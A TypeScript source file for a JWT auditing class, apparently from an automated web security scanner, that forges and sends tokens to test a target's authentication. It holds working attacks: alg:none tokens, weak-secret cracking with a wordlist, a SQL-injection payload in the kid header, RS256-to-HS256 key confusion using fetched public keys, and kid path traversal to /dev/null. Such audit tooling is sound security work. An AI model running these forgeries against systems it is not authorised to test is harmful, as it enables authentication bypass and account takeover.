import jwt from 'jsonwebtoken';
import type { RequestCoordinator } from '../shared/request-coordinator';
import type { HttpRequest, HttpResponse } from '../shared/types/common';
import { jwk_to_pem, resign_rs_to_hs, forge_kid_path_traversal, type JWK } from './jwt-forge';

export type JWTAttack =
  | 'alg_none'
  | 'rs256_to_hs256'
  | 'kid_injection'
  | 'kid_path_traversal'
  | 'no_signature_verification'
  | 'exp_bypass'
  | 'weak_secret';

export interface JWTAuditResult {
  attack: JWTAttack;
  detected: boolean;
  confidence: number;
  evidence_response: HttpResponse | null;
  notes: string[];
}

const WEAK_SECRETS = [
  'secret', 'password', '123456', 'qwerty', 'admin',
  'your-256-bit-secret', 'your_jwt_secret', 'jwt_secret',
  'supersecret', 'changeme', '', 'development', 'test',
  'dev', 'prod', 'null', 'undefined', 'none',
];

export class JWTAuditor {
  constructor(private coordinator: RequestCoordinator, private agent_id: string) {}

  /**
   * 원본 JWT 토큰이 유효하다는 전제 하에 여러 공격 벡터를 시도한다.
   * authenticated_request: JWT가 이미 포함된 인증된 요청 샘플
   * jwt_header_name: 'Authorization' | 'X-JWT' 등
   * jwt_scheme: 'Bearer' | '' (직접 토큰)
   */
  async audit(
    authenticated_request: HttpRequest,
    jwt_token: string,
    jwt_header_name = 'Authorization',
    jwt_scheme = 'Bearer ',
  ): Promise<JWTAuditResult[]> {
    const results: JWTAuditResult[] = [];
    const parsed = this.parse_token(jwt_token);
    if (!parsed) {
      return [
        {
          attack: 'no_signature_verification',
          detected: false,
          confidence: 0,
          evidence_response: null,
          notes: ['JWT 파싱 실패'],
        },
      ];
    }

    // baseline: 정상 토큰 응답 상태
    const baseline_resp = await this.try_send(
      authenticated_request,
      jwt_token,
      jwt_header_name,
      jwt_scheme,
    );

    // Attack 1: alg:none
    {
      const malformed_header = { alg: 'none', typ: 'JWT' };
      const payload = { ...parsed.payload, exp: Math.floor(Date.now() / 1000) + 9999999 };
      const none_token =
        this.base64url(JSON.stringify(malformed_header)) +
        '.' +
        this.base64url(JSON.stringify(payload)) +
        '.';
      const resp = await this.try_send(
        authenticated_request,
        none_token,
        jwt_header_name,
        jwt_scheme,
      );
      results.push({
        attack: 'alg_none',
        detected: this.accepted(baseline_resp, resp),
        confidence: this.accepted(baseline_resp, resp) ? 0.99 : 0,
        evidence_response: resp,
        notes: [`alg:none 응답 상태=${resp?.status ?? 'err'}`],
      });
    }

    // Attack 2: exp 조작 (만료된 토큰으로 교체)
    {
      const expired_payload = { ...parsed.payload, exp: 1 };
      const expired_token = this.resign_hs(
        parsed.header,
        expired_payload,
        'dummy_secret_XYZ',
      );
      if (expired_token) {
        const resp = await this.try_send(
          authenticated_request,
          expired_token,
          jwt_header_name,
          jwt_scheme,
        );
        results.push({
          attack: 'exp_bypass',
          detected: this.accepted(baseline_resp, resp),
          confidence: this.accepted(baseline_resp, resp) ? 0.9 : 0,
          evidence_response: resp,
          notes: [`exp=1로 조작된 토큰 수락 여부 확인, 상태=${resp?.status ?? 'err'}`],
        });
      }
    }

    // Attack 3: 약한 HS256 시크릿 크래킹
    const alg = parsed.header.alg;
    if (typeof alg === 'string' && alg.startsWith('HS')) {
      for (const secret of WEAK_SECRETS) {
        try {
          jwt.verify(jwt_token, secret);
          results.push({
            attack: 'weak_secret',
            detected: true,
            confidence: 0.99,
            evidence_response: null,
            notes: [`HS256 시크릿 크래킹 성공: "${secret.slice(0, 20)}"`],
          });
          break;
        } catch {
          // next
        }
      }
    }

    // Attack 4: kid injection
    {
      const kid_header = { ...parsed.header, kid: "' OR 1=1--" };
      const tampered = this.resign_hs(kid_header, parsed.payload, 'test');
      if (tampered) {
        const resp = await this.try_send(
          authenticated_request,
          tampered,
          jwt_header_name,
          jwt_scheme,
        );
        if (this.accepted(baseline_resp, resp)) {
          results.push({
            attack: 'kid_injection',
            detected: true,
            confidence: 0.85,
            evidence_response: resp,
            notes: ['kid 헤더에 SQLi 페이로드 삽입 시 수락됨'],
          });
        }
      }
    }

    // Attack 5: RS256 → HS256 key confusion.
    // 비대칭 서명 토큰인데 서버가 공개키를 HMAC 시크릿으로 오용하면, JWKS의 공개키로
    // HS256 재서명한 토큰이 통과한다.
    if (typeof alg === 'string' && /^(RS|ES|PS)/.test(alg)) {
      const jwks = await this.fetch_jwks(authenticated_request.url);
      for (const jwk of jwks) {
        const pem = jwk_to_pem(jwk);
        if (!pem) continue;
        const forged = resign_rs_to_hs(
          { ...parsed.payload, exp: Math.floor(Date.now() / 1000) + 9_999_999 },
          pem,
        );
        if (!forged) continue;
        const resp = await this.try_send(authenticated_request, forged, jwt_header_name, jwt_scheme);
        if (this.accepted(baseline_resp, resp)) {
          results.push({
            attack: 'rs256_to_hs256',
            detected: true,
            confidence: 0.97,
            evidence_response: resp,
            notes: [`JWKS 공개키(kid=${String(jwk.kid ?? 'n/a')})를 HS256 시크릿으로 재사용 시 수락됨`],
          });
          break;
        }
      }
    }

    // Attack 6: kid path traversal (kid → /dev/null 빈 파일 → 빈 시크릿 서명 통과).
    {
      const forged = forge_kid_path_traversal({
        ...parsed.payload,
        exp: Math.floor(Date.now() / 1000) + 9_999_999,
      });
      if (forged) {
        const resp = await this.try_send(authenticated_request, forged, jwt_header_name, jwt_scheme);
        if (this.accepted(baseline_resp, resp)) {
          results.push({
            attack: 'kid_path_traversal',
            detected: true,
            confidence: 0.9,
            evidence_response: resp,
            notes: ['kid를 /dev/null 로 지정하고 빈 시크릿으로 서명한 토큰이 수락됨'],
          });
        }
      }
    }

    return results;
  }

  /** 인증 대상 origin에서 JWKS 후보 경로를 coordinator(스코프 안전)로 조회한다. */
  private async fetch_jwks(sample_url: string): Promise<JWK[]> {
    let origin: string;
    try {
      origin = new URL(sample_url).origin;
    } catch {
      return [];
    }
    const paths = ['/.well-known/jwks.json', '/jwks.json', '/oauth/jwks', '/api/jwks', '/.well-known/openid-configuration'];
    for (const path of paths) {
      try {
        const resp = await this.coordinator.execute(this.agent_id, {
          method: 'GET',
          url: `${origin}${path}`,
          headers: {},
        });
        if (resp.status !== 200) continue;
        const data = JSON.parse(resp.body) as { keys?: JWK[]; jwks_uri?: string };
        if (Array.isArray(data.keys) && data.keys.length > 0) return data.keys;
      } catch {
        // 다음 후보
      }
    }
    return [];
  }

  private parse_token(token: string): { header: Record<string, unknown>; payload: Record<string, unknown> } | null {
    const parts = token.split('.');
    if (parts.length !== 3) return null;
    try {
      const header = JSON.parse(Buffer.from(parts[0], 'base64').toString('utf-8'));
      const payload = JSON.parse(Buffer.from(parts[1], 'base64').toString('utf-8'));
      return { header, payload };
    } catch {
      return null;
    }
  }

  private base64url(data: string): string {
    return Buffer.from(data).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
  }

  private resign_hs(
    header: Record<string, unknown>,
    payload: Record<string, unknown>,
    secret: string,
  ): string | null {
    try {
      const alg = typeof header.alg === 'string' ? (header.alg as jwt.Algorithm) : 'HS256';
      return jwt.sign(payload, secret, {
        algorithm: alg,
        header: { alg, ...header } as jwt.JwtHeader,
      });
    } catch {
      return null;
    }
  }

  private async try_send(
    base: HttpRequest,
    token: string,
    header_name: string,
    scheme: string,
  ): Promise<HttpResponse | null> {
    try {
      const headers = { ...base.headers, [header_name]: `${scheme}${token}` };
      return await this.coordinator.execute(this.agent_id, { ...base, headers });
    } catch {
      return null;
    }
  }

  private accepted(baseline: HttpResponse | null, probe: HttpResponse | null): boolean {
    if (!baseline || !probe) return false;
    // baseline이 2xx/3xx 이고 probe도 동일 계열이면 "수락"으로 간주
    return baseline.status < 400 && probe.status < 400;
  }
}
